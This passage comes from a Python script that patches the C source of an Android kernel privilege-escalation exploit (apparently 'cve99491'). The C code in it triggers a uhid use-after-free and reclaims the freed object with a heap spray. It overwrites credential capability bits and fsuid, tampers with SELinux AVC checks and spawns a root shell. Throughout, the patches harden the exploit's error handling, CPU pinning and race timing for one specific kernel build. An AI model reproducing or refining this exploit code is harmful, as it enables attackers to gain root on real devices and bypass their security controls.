        "        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))\n"
        "            break;\n"
        "        if (n <= 0)\n"
        "            break;\n"
        "        tot += (size_t)n;\n"
        "    }\n"
    )
    if text.count(_old) != 1:
        die("trace_read_cpu loop not found")
    text = text.replace(_old, _new)

    # Helper for best-effort cleanup unlinks with diagnostics.
    _anchor = "/* --- wait-mode child -------------------------------------------------- */\n"
    if text.count(_anchor) != 1:
        die("wait-mode child anchor not found")
    _helper = (
        "static void unlink_warn(const char *path) {\n"
        "    if (unlink(path) != 0 && errno != ENOENT)\n"
        "        fprintf(stderr, \"[-] unlink %s errno=%d\\n\", path, errno);\n"
        "}\n\n"
    )
    text = text.replace(_anchor, _helper + _anchor)

    _old = (
        "    close(cf);\n"
        "    unlink(\"/data/local/tmp/ksu.cfg\");\n"
    )
    _new = (
        "    close(cf);\n"
        "    if (unlink(\"/data/local/tmp/ksu.cfg\") != 0 && errno != ENOENT)\n"
        "        fprintf(stderr, \"[-] child: unlink ksu.cfg errno=%d\\n\",\n"
        "                errno);\n"
    )
    if text.count(_old) != 1:
        die("child unlink ksu.cfg not found")
    text = text.replace(_old, _new)

    _old = (
        "    unlink(\"/data/local/tmp/go.flag\");\n"
        "    unlink(\"/data/local/tmp/ksu.cfg\");\n"
        "    unlink(\"/data/local/tmp/cve99491.out\");\n"
        "    unlink(\"/data/local/tmp/cve99491.exec.out\");\n"
        "    unlink(\"/data/local/tmp/cve99491.sh.out\");\n"
        "    unlink(\"/data/local/tmp/cve99491.ksu.out\");\n"
    )
    _new = (
        "    unlink_warn(\"/data/local/tmp/go.flag\");\n"
        "    unlink_warn(\"/data/local/tmp/ksu.cfg\");\n"
        "    unlink_warn(\"/data/local/tmp/cve99491.out\");\n"
        "    unlink_warn(\"/data/local/tmp/cve99491.exec.out\");\n"
        "    unlink_warn(\"/data/local/tmp/cve99491.sh.out\");\n"
        "    unlink_warn(\"/data/local/tmp/cve99491.ksu.out\");\n"
    )
    if text.count(_old) != 1:
        die("main precleanup unlinks not found")
    text = text.replace(_old, _new)

    _old = "        unlink(\"/data/local/tmp/go.flag\");\n"
    if text.count(_old) != 1:
        die("final unlink go.flag not found")
    text = text.replace(_old,
                        "        unlink_warn(\"/data/local/tmp/go.flag\");\n")

    # child_final_stage: O_NOFOLLOW|O_CLOEXEC + diagnostics for proof files.
    _opens = [
        ("/data/local/tmp/cve99491.ksu.out", "ksu.out", "of", "        "),
        ("/data/local/tmp/cve99491.exec.out", "exec.out", "of", "            "),
        ("/data/local/tmp/cve99491.out", "child.out", "pf", "        "),
        ("/data/local/tmp/cve99491.sh.out", "sh.out", "of", "        "),
    ]
    for _path, _tag, _var, _ind in _opens:
        _cont = _ind + "              "
        _old = (
            _ind + "int %s = open(\"%s\",\n" % (_var, _path)
            + _cont + "O_CREAT | O_WRONLY | O_TRUNC, 0644);\n"
            + _ind + "if (%s >= 0) {\n" % _var
        )
        if text.count(_old) != 1:
            die("proof file open block not found: " + _tag)
        _new = (
            _ind + "int %s = open(\"%s\",\n" % (_var, _path)
            + _cont + "O_CREAT | O_WRONLY | O_TRUNC |\n"
            + _cont + "O_NOFOLLOW | O_CLOEXEC, 0644);\n"
            + _ind + "if (%s < 0)\n" % _var
            + _ind + "    fprintf(stderr, \"[-] child: open %s errno=%%d\\n\",\n"
            % _tag
            + _ind + "            errno);\n"
            + _ind + "else {\n"
        )
        if _tag == "exec.out":
            _new = (
                _ind + "int %s = open(\"%s\",\n" % (_var, _path)
                + _cont + "O_CREAT | O_WRONLY | O_TRUNC |\n"
                + _cont + "O_NOFOLLOW | O_CLOEXEC, 0644);\n"
                + _ind + "if (%s < 0) {\n" % _var
                + _ind + "    fprintf(stderr, \"[-] child exec: open "
                + _tag + " \"\n"
                + _ind + "            \"errno=%d\\n\", errno);\n"
                + _ind + "    _exit(112);\n"
                + _ind + "}\n"
                + _ind + "{\n"
            )
        text = text.replace(_old, _new)

    # direct_uaf_write failures must stop the capability sequence instead
    # of being silently ignored.
    _cap_pairs = [
        (
            "        if (need_prm) {\n"
            "            (void)direct_uaf_write(R + 0x2e, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "            (void)direct_uaf_write(R + 0x32, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "        }\n",
            "        if (need_prm) {\n"
            "            if (direct_uaf_write(R + 0x2e, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "            if (direct_uaf_write(R + 0x32, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "        }\n",
        ),
        (
            "        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL ||\n"
            "            need_prm) {\n"
            "            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "        }\n",
            "        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL ||\n"
            "            need_prm) {\n"
            "            if (direct_uaf_write(R + 0x36, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "        }\n",
        ),
        (
            "        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {\n"
            "            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "            fired_w2 = 1;\n"
            "        }\n",
            "        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {\n"
            "            if (direct_uaf_write(R + 0x3a, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "            fired_w2 = 1;\n"
            "        }\n",
        ),
        (
            "        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||\n"
            "            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {\n"
            "            (void)direct_uaf_write(R + 0x3e, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "        }\n",
            "        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||\n"
            "            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {\n"
            "            if (direct_uaf_write(R + 0x3e, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "        }\n",
        ),
        (
            "        if (caps[3] != 0) {\n"
            "            (void)direct_uaf_write_syn(R + 0x4, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "        }\n",
            "        if (caps[3] != 0) {\n"
            "            if (direct_uaf_write_syn(R + 0x4, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "        }\n",
        ),
        (
            "        if (caps[5] != 0) {\n"
            "            (void)direct_uaf_write_syn(R + 0x18, spray_n, spread_ms);\n"
            "            spray_drain();\n"
            "        }\n",
            "        if (caps[5] != 0) {\n"
            "            if (direct_uaf_write_syn(R + 0x18, spray_n, spread_ms) < 0) {\n"
            "                fprintf(stderr, \"[-] caps: UAF write failed\\n\");\n"
            "                break;\n"
            "            }\n"
            "            spray_drain();\n"
            "        }\n",
        ),
    ]
    for _old, _new in _cap_pairs:
        if text.count(_old) != 1:
            die("caps UAF write block not found")
        text = text.replace(_old, _new)

    _old = (
        "    (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);\n"
        "    spray_drain();\n"
        "    int avc_max_rounds = (int)attempts;\n"
        "    if (avc_max_rounds < 1) avc_max_rounds = 4;\n"
        "    else if (avc_max_rounds > 16) avc_max_rounds = 16;\n"
        "    printf(\"[*] avc: max_rounds=%d (--attempts=%ld)\\n\", avc_max_rounds, attempts);\n"
    )
    _new = (
        "    if (direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0) {\n"
        "        fprintf(stderr, \"[-] avc: fsuid zero write failed\\n\");\n"
        "        if (go >= 0) {\n"
        "            char q = 'Q';\n"
        "            (void)!write(go, &q, 1);\n"
        "        }\n"
        "        _exit(1);\n"
        "    }\n"
        "    spray_drain();\n"
        "    if (attempts < 1)\n"
        "        attempts = 4;\n"
        "    else if (attempts > 16)\n"
        "        attempts = 16;\n"
        "    int avc_max_rounds = (avc_sched_n > 0) ? avc_sched_n : (int)attempts;\n"
        "    if (avc_max_rounds < 1)\n"
        "        avc_max_rounds = 4;\n"
        "    else if (avc_max_rounds > 16)\n"
        "        avc_max_rounds = 16;\n"
        "    if (avc_sched_n > 0)\n"
        "        printf(\"[*] avc: max_rounds=%d (hybrid schedule) \"\n"
        "               \"avc_tries=%ld (0=auto)\\n\",\n"
        "               avc_max_rounds, avc_tries);\n"
        "    else\n"
        "        printf(\"[*] avc: max_rounds=%d (avc_rounds=%ld) \"\n"
        "               \"avc_tries=%ld (0=auto)\\n\",\n"
        "               avc_max_rounds, attempts, avc_tries);\n"
    )
    if text.count(_old) != 1:
        die("avc fsuid/attempts block not found")
    text = text.replace(_old, _new)

    # AVC mode writes: check return values instead of discarding them.
    _avc_checks = [
        (
            "            if (!rb.open_ok) {\n"
            "                (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);\n"
            "                spray_drain();\n"
            "                b_rc = 1;\n"
            "                break;\n"
            "            }\n",
            "            if (!rb.open_ok) {\n"
            "                if (direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0)\n"
            "                    fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
            "                spray_drain();\n"
            "                b_rc = 1;\n"
            "                break;\n"
            "            }\n",
        ),
        (
            "                    (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                           spread_ms);\n"
            "                    spray_drain();\n"
            "                    sleep_ms_exact(cur_delay);\n",
            "                    if (direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                         spread_ms) < 0) {\n"
            "                        fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
            "                        wfail = 1;\n"
            "                        break;\n"
            "                    }\n"
            "                    spray_drain();\n"
            "                    sleep_ms_exact(cur_delay);\n",
        ),
        (
            "                for (int ci = 0; ci < rep_n; ci++) {\n"
            "                    (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                           spread_ms);\n"
            "                    spray_drain();\n"
            "                }\n",
            "                int wfail = 0;\n"
            "                for (int ci = 0; ci < rep_n; ci++) {\n"
            "                    if (direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                         spread_ms) < 0) {\n"
            "                        fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
            "                        wfail = 1;\n"
            "                        break;\n"
            "                    }\n"
            "                    spray_drain();\n"
            "                }\n"
            "                if (wfail)\n"
            "                    break;\n",
        ),
        (
            "            } else if (cur_mode == 2) {\n"
            "                int wfail = 0;\n"
            "                int tries = (avc_tries > 0)\n"
            "                    ? (int)avc_tries : (hybrid ? 1 : 2);\n"
            "                int ci0 = rep_n - 1;\n"
            "                for (int k = 0; k < rep_n && !avc_ok && !wfail; k++) {\n"
            "                    int ci = (ci0 - k + rep_n) % rep_n;\n"
            "                    for (int t = 0; t < tries && !avc_ok; t++) {\n"
            "                        (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                               spread_ms);\n"
            "                        spray_drain();\n"
            "                        sleep_ms_exact(cur_delay);\n",
            "            } else if (cur_mode == 2) {\n"
            "                int wfail = 0;\n"
            "                int tries = (avc_tries > 0)\n"
            "                    ? (int)avc_tries : (hybrid ? 1 : 2);\n"
            "                int ci0 = rep_n - 1;\n"
            "                for (int k = 0; k < rep_n && !avc_ok && !wfail; k++) {\n"
            "                    int ci = (ci0 - k + rep_n) % rep_n;\n"
            "                    for (int t = 0; t < tries && !avc_ok; t++) {\n"
            "                        if (direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                             spread_ms) < 0) {\n"
            "                            fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
            "                            wfail = 1;\n"
            "                            break;\n"
            "                        }\n"
            "                        spray_drain();\n"
            "                        sleep_ms_exact(cur_delay);\n",
        ),
        (
            "                int ci = 0;\n"
            "                (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                       spread_ms);\n"
            "                spray_drain();\n"
            "                sleep_ms_exact(cur_delay);\n",
            "                int ci = 0;\n"
            "                if (direct_uaf_write(rb.cand[ci] + 28, spray_n,\n"
            "                                     spread_ms) < 0) {\n"
            "                    fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
            "                    break;\n"
            "                }\n"
            "                spray_drain();\n"
            "                sleep_ms_exact(cur_delay);\n",
        ),
    ]
    for _old, _new in _avc_checks:
        if text.count(_old) != 1:
            die("avc UAF write block not found")
        text = text.replace(_old, _new)

    # M3: reflect a child that exits non-zero during the final-stage wait.
    _old = (
        "            if (r == child) {\n"
        "                printf(\"[+] child shell exited status=%#x\\n\", status);\n"
        "                break;\n"
        "            }\n"
    )
    _new = (
        "            if (r == child) {\n"
        "                printf(\"[+] child shell exited status=%#x\\n\", status);\n"
        "                if (!(WIFEXITED(status) && WEXITSTATUS(status) == 0))\n"
        "                    final_stage_ok = 0;\n"
        "                break;\n"
        "            }\n"
    )
    if text.count(_old) != 1:
        die("child waitpid block not found")
    text = text.replace(_old, _new)

    # L4: debug log used the old cred size literal.
    _old = 'fprintf(stderr, "[t] req=0xb0 site=%#llx ptr=%#llx\\n",'
    _new = 'fprintf(stderr, "[t] req=0xa8 site=%#llx ptr=%#llx\\n",'
    if text.count(_old) == 1:
        text = text.replace(_old, _new)

    # --- timing / affinity hardening (garnet 5.10.246 profile) ----------
    # Mirrors sesame's verified-pin read-back + fallback and its short
    # event-driven timing (1 ms guards, 1 ms polls) instead of long blind
    # sleeps.  All timing anchors below are in the already-patched text.
    _timing_edits = []

    _timing_edits.append((
        "profile constants comment",
        r"""#define CRED_REQ 0xa8ULL        /* sizeof(struct cred) */""",
        r"""/* garnet 5.10.246 release (5.10.246-android12-9-00021-gc9ff65e4f0d7-
 * ab15866348): sizeof(struct cred) = 168 (0xa8), cred->security at +120
 * (0x78).  The profile's trace.gfp (offset 20, size 4) is for page-alloc
 * tracing; this cred/blob trace path does not use it. */
#define CRED_REQ 0xa8ULL        /* sizeof(struct cred) = 168 */""",
    ))

    _timing_edits.append((
        "spray layout comment",
        r"""#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24""",
        r"""/* 1664-byte AF_UNIX SOCK_STREAM messages are the upstream kmalloc-2k
 * reclaim layout for the freed input_dev. */
#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24
#define UAF_TRIGGER_GUARD_MS 1L""",
    ))

    _timing_edits.append((
        "monotonic sleep + pin helpers",
        r"""static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}""",
        r"""static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static long long now_us_mono(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000000LL + ts.tv_nsec / 1000;
}

static void sleep_us_exact(long long us) {
    struct timespec ts;

    if (us <= 0)
        return;
    ts.tv_sec = (time_t)(us / 1000000LL);
    ts.tv_nsec = (long)((us % 1000000LL) * 1000LL);
    while (nanosleep(&ts, &ts) != 0) {
        if (errno != EINTR) {
            perror("nanosleep");
            return;
        }
    }
}

static void sleep_until_us(long long deadline_us) {
    long long now = now_us_mono();

    if (deadline_us > now)
        sleep_us_exact(deadline_us - now);
}

/* Exact pin with a read-back: sesame's lesson is that a successful
 * sched_setaffinity alone can still be overridden by vendor/cpuset masks. */
static int cpu_mask_is_exact(const cpu_set_t *mask, int cpu) {
    int n = 0;

    if (cpu < 0 || cpu >= CPU_SETSIZE)
        return 0;
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, mask))
            n++;
    return n == 1 && CPU_ISSET(cpu, mask);
}

static int pin_cpu_exact(int cpu, const char *who) {
    cpu_set_t one, rb;

    if (cpu < 0 || cpu >= CPU_SETSIZE)
        return -1;
    CPU_ZERO(&one);
    CPU_SET(cpu, &one);
    if (sched_setaffinity(0, sizeof(one), &one) != 0) {
        fprintf(stderr, "[!] pin %s: set cpu%d errno=%d\n", who, cpu, errno);
        return -1;
    }
    CPU_ZERO(&rb);
    if (sched_getaffinity(0, sizeof(rb), &rb) != 0) {
        fprintf(stderr, "[!] pin %s: read-back cpu%d errno=%d\n",
                who, cpu, errno);
        return -1;
    }
    if (!cpu_mask_is_exact(&rb, cpu)) {
        int n = 0;

        for (int c = 0; c < CPU_SETSIZE; c++)
            if (CPU_ISSET(c, &rb))
                n++;
        fprintf(stderr, "[!] pin %s: read-back for cpu%d not exact (%d cpu%s)\n",
                who, cpu, n, n == 1 ? "" : "s");
        return -1;
    }
    return 0;
}

/* Prefer `pref`, then try the other CPUs in `allowed`; every accepted pin is
 * read-back verified. */
static int pin_cpu_preferred(int pref, const cpu_set_t *allowed,
                             const char *who) {
    if (pref >= 0 && pref < CPU_SETSIZE && CPU_ISSET(pref, allowed) &&
        pin_cpu_exact(pref, who) == 0)
        return pref;
    for (int c = 0; c < CPU_SETSIZE; c++) {
        if (!CPU_ISSET(c, allowed) || c == pref)
            continue;
        if (pin_cpu_exact(c, who) == 0) {
            fprintf(stderr, "[*] pin %s: cpu%d refused; moved to cpu%d\n",
                    who, pref, c);
            return c;
        }
    }
    fprintf(stderr, "[-] pin %s: no allowed CPU accepted an exact pin\n", who);
    return -1;
}""",
    ))

    _timing_edits.append((
        "pump_until_start poll 1ms",
        r"""    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)""",
        r"""    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            sleep_us_exact(1000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)""",
    ))

    _timing_edits.append((
        "spray_fire exact single-CPU fast path",
        r"""static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    int avail = 0, idx = 0;
    long per_cpu, extra;

    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    for (int c = 0; c < 8; c++)
        if (CPU_ISSET(c, &saved))
            avail++;
    if (avail <= 0)
        return -1;
    per_cpu = n / avail;
    extra = n % avail;
    for (int c = 0; c < 8; c++) {
        long count;

        if (!CPU_ISSET(c, &saved))
            continue;
        count = per_cpu + (idx++ < extra ? 1 : 0);
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        if (sched_setaffinity(0, sizeof(one), &one) != 0) {
            perror("sched_setaffinity");
            sched_setaffinity(0, sizeof(saved), &saved);
            return -1;
        }
        for (long i = 0; i < count; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return 0;
}""",
        r"""static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    int avail = 0;
    long per_cpu, extra;

    if (n <= 0)
        return 0;
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, &saved))
            avail++;
    if (avail <= 0)
        return -1;
    if (avail == 1) {
        /* direct_uaf_write_ex pinned and read-back verified this exact CPU
         * before freeing the target.  Keep every spray write on it and do
         * not round-trip sched_setaffinity per chunk. */
        for (long i = 0; i < n; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                return -1;
            }
        }
        return 0;
    }
    {
        int verified[CPU_SETSIZE];
        int nv = 0;

        for (int c = 0; c < CPU_SETSIZE; c++) {
            if (!CPU_ISSET(c, &saved))
                continue;
            if (pin_cpu_exact(c, "spray") == 0)
                verified[nv++] = c;
        }
        if (nv == 0) {
            (void)sched_setaffinity(0, sizeof(saved), &saved);
            return -1;
        }
        per_cpu = n / nv;
        extra = n % nv;
        for (int j = 0; j < nv; j++) {
            int c = verified[j];
            long count = per_cpu + (j < extra ? 1 : 0);

            CPU_ZERO(&one);
            CPU_SET(c, &one);
            if (sched_setaffinity(0, sizeof(one), &one) != 0 ||
                sched_getaffinity(0, sizeof(one), &one) != 0 ||
                !cpu_mask_is_exact(&one, c)) {
                fprintf(stderr, "[-] spray: lost cpu%d after read-back\n", c);
                (void)sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
            for (long i = 0; i < count; i++) {
                int p = (int)(i % SPRAY_PAIRS);
                if (write(spray_fd[p][0], buf, SPRAY_LEN) !=
                    (ssize_t)SPRAY_LEN) {
                    perror("spray write");
                    (void)sched_setaffinity(0, sizeof(saved), &saved);
                    return -1;
                }
            }
        }
        (void)sched_setaffinity(0, sizeof(saved), &saved);
    }
    return 0;
}""",
    ))

    _timing_edits.append((
        "spray_spread absolute deadline",
        r"""static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;
    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep(gap_us);
    }
    return 0;
}""",
        r"""static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long long start_us, total_us;

    if (n <= 0)
        return 0;
    if (ms < 1)
        ms = 1;
    start_us = now_us_mono();
    total_us = (long long)ms * 1000LL;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (c > 0) {
            /* Absolute schedule: syscall/sleep latency of earlier chunks
             * does not accumulate, so the total spread stays near `ms`. */
            long long due = start_us + total_us * c / (chunks - 1);

            sleep_until_us(due);
        }
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
    }
    return 0;
}""",
    ))

    _timing_edits.append((
        "spray_drain EINTR",
        r"""        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n <= 0)
                break;
        }""",
        r"""        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n < 0 && errno == EINTR)
                continue;
            if (n <= 0)
                break;
        }""",
    ))

    _timing_edits.append((
        "trace_prepare 30ms exact",
        r"""    trace_kick();
    usleep(30000);
    trace_wr(TR_PATH "/tracing_on", "0");""",
        r"""    trace_kick();
    sleep_us_exact(30000);  /* sesame's 30 ms discovery settle */
    trace_wr(TR_PATH "/tracing_on", "0");""",
    ))

    _timing_edits.append((
        "direct_uaf declaration",
        r"""    int rc = -1;
    cpu_set_t saved_aff, one_aff;
    int pinned = 0;""",
        r"""    int rc = -1;
    cpu_set_t saved_aff;
    int pinned = 0;""",
    ))

    _timing_edits.append((
        "direct_uaf pin before drain + fallback",
        r"""    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    spray_drain();
    if (sched_getaffinity(0, sizeof(saved_aff), &saved_aff) < 0) {
        perror("sched_getaffinity");
        goto out;
    }
    {
        int cpu = sched_getcpu();

        if (cpu < 0 || cpu >= CPU_SETSIZE ||
            !CPU_ISSET(cpu, &saved_aff)) {
            for (cpu = 0; cpu < CPU_SETSIZE; cpu++)
                if (CPU_ISSET(cpu, &saved_aff))
                    break;
        }
        if (cpu >= CPU_SETSIZE) {
            fprintf(stderr, "[-] direct_uaf: empty CPU affinity mask\n");
            goto out;
        }
        CPU_ZERO(&one_aff);
        CPU_SET(cpu, &one_aff);
        if (sched_setaffinity(0, sizeof(one_aff), &one_aff) != 0) {
            perror("sched_setaffinity");
            goto out;
        }
        pinned = 1;
    }
    uhid_destroy(fd_t);""",
        r"""    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    if (sched_getaffinity(0, sizeof(saved_aff), &saved_aff) < 0) {
        perror("sched_getaffinity");
        goto out;
    }
    {
        int cpu = sched_getcpu();

        if (cpu < 0 || cpu >= CPU_SETSIZE ||
            !CPU_ISSET(cpu, &saved_aff)) {
            for (cpu = 0; cpu < CPU_SETSIZE; cpu++)
                if (CPU_ISSET(cpu, &saved_aff))
                    break;
        }
        if (cpu >= CPU_SETSIZE) {
            fprintf(stderr, "[-] direct_uaf: empty CPU affinity mask\n");
            goto out;
        }
        pinned = 1;  /* any attempted pin is undone at out */
        if (pin_cpu_preferred(cpu, &saved_aff, "uaf") < 0)
            goto out;
    }
    /* Drain previous skbs while pinned, free the target on the verified
     * CPU, then restore the caller's mask before spraying: spray_fire()
     * distributes allocations over CPUs in the current affinity mask, so
     * leaving the single-CPU pin active would confine the reclaim spray
     * to one CPU and could miss the freed slot. */
    spray_drain();
    uhid_destroy(fd_t);
    (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
    pinned = 0;""",
    ))

    _timing_edits.append((
        "direct_uaf post-trigger guard",
        r"""    (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
    pinned = 0;
    usleep(150000);
    rc = 0;""",
        r"""    /* garnet 5.10.246 uhid_char_write calls hid_input_report()
     * synchronously (vmlinux disassembly), so the vals[] store has landed
     * before write() returns.  Keep one short sesame-style guard instead
     * of the old fixed 150 ms sleep before teardown. */
    sleep_ms_exact(UAF_TRIGGER_GUARD_MS);
    rc = 0;""",
    ))

    _timing_edits.append((
        "leak pin read-back",
        r"""        {
            cpu_set_t set;

            CPU_ZERO(&set);
            CPU_SET(lcpu, &set);
            if (sched_setaffinity(0, sizeof(set), &set) != 0) {
                perror("sched_setaffinity");
                return 1;
            }
        }""",
        r"""        if (pin_cpu_exact(lcpu, "leak") != 0) {
            fprintf(stderr, "[-] leak: cpu%d pin not verified\n", lcpu);
            return 1;
        }""",
    ))

    _timing_edits.append((
        "main pin read-back",
        r"""    {
        cpu_set_t set;

        CPU_ZERO(&set);
        for (int c = 0; c < 8; c++) {
            if (cpu & (1 << c)) CPU_SET(c, &set);
        }
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
    }""",
        r"""    {
        cpu_set_t set, rb;
        int want = 0, got = 0;

        CPU_ZERO(&set);
        for (int c = 0; c < 8; c++) {
            if (cpu & (1 << c)) {
                CPU_SET(c, &set);
                want++;
            }
        }
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
        CPU_ZERO(&rb);
        if (sched_getaffinity(0, sizeof(rb), &rb) != 0) {
            perror("sched_getaffinity");
            return 1;
        }
        for (int c = 0; c < 8; c++)
            if ((cpu & (1 << c)) && CPU_ISSET(c, &rb))
                got++;
        if (!got) {
            fprintf(stderr, "[-] affinity read-back is empty\n");
            return 1;
        }
        if (got != want) {
            fprintf(stderr,
                    "[!] affinity read-back dropped %d of %d requested CPU(s):",
                    want - got, want);
            for (int c = 0; c < 8; c++)
                if (CPU_ISSET(c, &rb))
                    fprintf(stderr, " %d", c);
            fprintf(stderr, "\n");
        }
    }""",
    ))

    _timing_edits.append((
        "child AVC pin read-back",
        r"""            {
                cpu_set_t one;

                CPU_ZERO(&one);
                CPU_SET(cpu, &one);
                (void)sched_setaffinity(0, sizeof(one), &one);
            }""",
        r"""            {
                cpu_set_t allowed;
                int want = cpu;
                int got = -1;
                int have_mask = sched_getaffinity(0, sizeof(allowed),
                                                  &allowed) == 0;

                if (have_mask) {
                    got = pin_cpu_preferred(want, &allowed, "avc-child");
                    if (got < 0)
                        (void)sched_setaffinity(0, sizeof(allowed), &allowed);
                }
                if (got >= 0) {
                    cpu = got;
                } else {
                    int now = sched_getcpu();

                    if (now < 0 || !have_mask || !CPU_ISSET(now, &allowed)) {
                        now = -1;
                        if (have_mask)
                            for (int c = 0; c < CPU_SETSIZE; c++)
                                if (CPU_ISSET(c, &allowed)) {
                                    now = c;
                                    break;
                                }
                    }
                    cpu = now < 0 ? 0 : now;
                    fprintf(stderr,
                            "[!] avc-child: cpu%d pin unverified; "
                            "using cpu%d\n", want, cpu);
                }
            }""",
    ))

    _timing_edits.append((
        "child AVC trace guards 1ms",
        r"""            trace_reset();
            usleep(10000);
            trace_wr(TR_PATH "/tracing_on", "1");
            usleep(1000);
            (void)!write(efd, "0", 1);
            close(efd);
            efd = -1;
            usleep(5000);
            trace_wr(TR_PATH "/tracing_on", "0");
            usleep(5000);""",
        r"""            trace_reset();
            sleep_ms_exact(1);
            trace_wr(TR_PATH "/tracing_on", "1");
            sleep_ms_exact(1);
            (void)!write(efd, "0", 1);
            close(efd);
            efd = -1;
            /* Tracing writes are synchronous on this kernel; use one
             * short sesame-style guard between write/off/read. */
